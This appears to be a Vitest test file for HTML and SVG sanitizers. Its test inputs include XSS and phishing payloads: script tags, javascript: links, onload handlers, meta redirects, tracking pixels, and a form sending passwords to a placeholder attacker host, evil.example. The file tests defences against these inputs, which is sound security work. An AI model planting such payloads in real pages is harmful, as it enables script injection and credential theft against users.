import { describe, expect, it } from 'vitest'
import { sanitizeMarkdownHtml, sanitizeSvg } from '../sanitize'

describe('sanitizeMarkdownHtml', () => {
  it('strips interactive phishing, script, style, svg, media, and embed tags', () => {
    const dirty = [
      '<h2>Notice</h2>',
      '<form action="https://evil.example/steal"><input type="password" name="pw"><textarea></textarea><select><option>a</option></select><button formaction="https://evil.example">Login</button></form>',
      '<iframe src="https://evil.example"></iframe>',
      '<object data="https://evil.example/a.swf"></object>',
      '<embed src="https://evil.example/a.swf">',
      '<style>body { display: none; }</style>',
      '<link rel="stylesheet" href="https://evil.example/a.css">',
      '<meta http-equiv="refresh" content="0;url=https://evil.example">',
      '<base href="https://evil.example/">',
      '<svg onload="alert(1)"><circle r="10"/></svg>',
      '<picture><source srcset="https://evil.example/track.png"><img src="https://evil.example/track.png"></picture>',
      '<p style="position:fixed;inset:0" data-phish="1" onclick="alert(1)">Safe text</p>',
    ].join('')

    const clean = sanitizeMarkdownHtml(dirty, { forbidExternalImages: true })
    const doc = new DOMParser().parseFromString(clean, 'text/html')

    for (const forbidden of [
      'form',
      'input',
      'textarea',
      'select',
      'option',
      'button',
      'iframe',
      'object',
      'embed',
      'style',
      'link',
      'meta',
      'base',
      'svg',
      'picture',
      'source',
      'img',
    ]) {
      expect(doc.querySelector(forbidden), `<${forbidden}> must be stripped`).toBeNull()
    }
    const p = doc.querySelector('p')
    expect(p?.textContent).toBe('Safe text')
    expect(p?.getAttribute('style')).toBeNull()
    expect(p?.getAttribute('data-phish')).toBeNull()
    expect(p?.getAttribute('onclick')).toBeNull()
    expect(doc.querySelector('h2')?.textContent).toBe('Notice')
  })

  it('restricts anchor hrefs strictly to https/http/mailto and forces target="_blank" rel="noopener noreferrer"', () => {
    const dirty = [
      '<a href="https://docs.example.test/help">Safe HTTPS</a>',
      '<a href="http://docs.example.test/help">Safe HTTP</a>',
      '<a href="mailto:support@example.test">Mail</a>',
      '<a href="javascript:alert(1)">JS</a>',
      '<a href="data:text/html,<script>alert(1)</script>">Data</a>',
      '<a href="//evil.example/phish">ProtoRel</a>',
      '<a href="/admin/users">InternalRel</a>',
      '<a href="https://user:pass@evil.example">Creds</a>',
    ].join('')

    const clean = sanitizeMarkdownHtml(dirty)
    const doc = new DOMParser().parseFromString(clean, 'text/html')
    const anchors = [...doc.querySelectorAll('a')]

    expect(anchors[0]?.getAttribute('href')).toBe('https://docs.example.test/help')
    expect(anchors[0]?.getAttribute('target')).toBe('_blank')
    expect(anchors[0]?.getAttribute('rel')).toBe('noopener noreferrer')

    expect(anchors[1]?.getAttribute('href')).toBe('http://docs.example.test/help')
    expect(anchors[1]?.getAttribute('target')).toBe('_blank')
    expect(anchors[1]?.getAttribute('rel')).toBe('noopener noreferrer')

    expect(anchors[2]?.getAttribute('href')).toBe('mailto:support@example.test')
    expect(anchors[2]?.getAttribute('target')).toBe('_blank')
    expect(anchors[2]?.getAttribute('rel')).toBe('noopener noreferrer')

    for (const unsafeAnchor of anchors.slice(3)) {
      expect(unsafeAnchor.getAttribute('href')).toBeNull()
      expect(unsafeAnchor.getAttribute('target')).toBeNull()
      expect(unsafeAnchor.getAttribute('rel')).toBeNull()
    }
  })

  it('strips external and SVG images when forbidExternalImages is true while keeping safe same-origin raster images', () => {
    const dirty = [
      '<img src="https://tracker.evil.example/pixel.png" alt="tracker">',
      '<img src="/assets/banner.png" alt="local">',
      '<img src="/assets/evil.svg" alt="svg">',
      '<img src="https://cdn.example.test/a.%2573vg" alt="encoded-svg">',
      '<img src="https://cdn.example.test/a?format=svg" alt="query-svg">',
      '<img src="data:image/png;base64,iVBORw0KGgo=" alt="data">',
    ].join('')

    const restricted = sanitizeMarkdownHtml(dirty, { forbidExternalImages: true })
    const restrictedDoc = new DOMParser().parseFromString(restricted, 'text/html')
    const restrictedImgs = [...restrictedDoc.querySelectorAll('img')]
    expect(restrictedImgs).toHaveLength(1)
    expect(restrictedImgs[0]?.getAttribute('src')).toBe('/assets/banner.png')
    expect(restrictedImgs[0]?.getAttribute('referrerpolicy')).toBe('no-referrer')
    expect(restrictedImgs[0]?.getAttribute('loading')).toBe('lazy')

    // Even when external images are allowed (main-site admin announcements), SVG & data: images are stripped
    const mainSite = sanitizeMarkdownHtml(dirty, { forbidExternalImages: false })
    const mainDoc = new DOMParser().parseFromString(mainSite, 'text/html')
    const mainImgs = [...mainDoc.querySelectorAll('img')].map((img) => img.getAttribute('src'))
    expect(mainImgs).toEqual(['https://tracker.evil.example/pixel.png', '/assets/banner.png'])
  })
})

describe('sanitizeSvg', () => {
  it('preserves benign vector icon primitives while stripping dangerous tags and attributes', () => {
    const dirty = [
      '<svg viewBox="0 0 24 24" data-secret="1" style="background:url(https://evil.example/css)" onload="alert(1)">',
      '<style>body { display: none; }</style>',
      '<script>alert(1)</script>',
      '<a href="javascript:alert(1)" xlink:href="https://evil.example/phish"><path d="M1 1 L10 10" /></a>',
      '<image href="https://evil.example/track.png" xlink:href="https://evil.example/track2.png" width="10" height="10" />',
      '<filter id="f"><feImage href="https://evil.example/fe.svg" /></filter>',
      '<foreignObject><div>phish</div></foreignObject>',
      '<path d="M2 2 L20 20" fill="currentColor" style="fill:url(https://evil.example/x)" data-track="yes" />',
      '<circle cx="12" cy="12" r="5" />',
      '</svg>',
    ].join('')

    const clean = sanitizeSvg(dirty)
    const doc = new DOMParser().parseFromString(clean, 'image/svg+xml')

    for (const forbidden of ['style', 'script', 'a', 'image', 'feImage', 'foreignObject']) {
      expect(doc.querySelector(forbidden), `<${forbidden}> must be stripped`).toBeNull()
    }

    const svg = doc.querySelector('svg')
    expect(svg).not.toBeNull()
    expect(svg?.getAttribute('viewBox')).toBe('0 0 24 24')
    expect(svg?.getAttribute('style')).toBeNull()
    expect(svg?.getAttribute('onload')).toBeNull()
    expect(svg?.getAttribute('data-secret')).toBeNull()

    const paths = [...doc.querySelectorAll('path')]
    const styledPath = paths.find((el) => el.getAttribute('d') === 'M2 2 L20 20')
    expect(styledPath).toBeDefined()
    expect(styledPath?.getAttribute('fill')).toBe('currentColor')
    expect(styledPath?.getAttribute('style')).toBeNull()
    expect(styledPath?.getAttribute('data-track')).toBeNull()

    const circle = doc.querySelector('circle')
    expect(circle?.getAttribute('cx')).toBe('12')
    expect(circle?.getAttribute('r')).toBe('5')

    expect(clean).not.toMatch(/\b(?:xlink:)?href\s*=/i)
    expect(clean).not.toMatch(/\bstyle\s*=/i)
  })
})
